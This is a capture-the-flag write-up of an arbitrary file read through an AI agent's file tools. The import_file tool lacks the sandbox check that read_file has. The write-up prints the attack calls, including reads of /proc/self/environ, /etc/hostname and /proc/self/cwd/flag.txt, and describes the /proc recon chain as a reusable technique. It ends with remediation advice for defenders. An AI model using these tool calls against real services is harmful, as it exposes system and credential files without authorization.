# Beginner L4 — The File Manager

| | |
|---|---|
| **Class** | Missing authorization check on sibling tool (inconsistent sandboxing) |
| **CWE** | CWE-22, CWE-284 (Improper Access Control) |
| **OWASP LLM** | LLM06:2025 — Excessive Agency |
| **Severity** | Medium (assessed) |
| **Flag** | `flag-XXXXXX` (redacted) |

## The target

A file manager with two file tools: `read_file` (sandboxed to the data
directory) and `import_file` (imports a file into the workspace by path).

## Establishing the surface

The asymmetry was the vulnerability:

```text
read_file("../flag.txt")        → Access denied. Data directory only.
import_file("/etc/hostname")    → SUCCESS  (ctf-session-…)
import_file("/flag.txt")        → not found
import_file("/app/flag.txt")    → not found
import_file("/proc/self/environ") → SUCCESS (revealed mcpuser, k8s mounts)
import_file("/proc/self/mountinfo") → SUCCESS (empty-dir layout)
import_file("/proc/1/environ")  → permission denied
```

`import_file` accepted absolute paths with no sandbox check at all — proven
with `/etc/hostname`. The flag wasn't at any guessed absolute path; the
locator was `/proc/self/cwd`, the service's own working directory:

```text
import_file("/proc/self/cwd/flag.txt")
→ flag-XXXXXX
```

## Root cause

Two tools, same filesystem, different enforcement. `read_file` got the
sandbox; `import_file` — which reaches the same files — did not. The check
lived at one door while the other stood open.

## Impact

Arbitrary file read as the service account. The `/proc` recon chain
(environ → mountinfo → cwd) is a reusable technique for locating targets in
containerized services where absolute paths are unpredictable.

## Remediation

1. Enforce the sandbox in ONE place — a shared path-resolution layer every
   file tool calls — not per-tool.
2. `import_file` needs the same canonical-path check as `read_file`: resolve,
   verify under root, reject `..` and absolute escapes.
3. Consider whether `import_file` should exist at all for untrusted callers;
   "import" semantics that read arbitrary host paths are an exfiltration
   primitive by design.
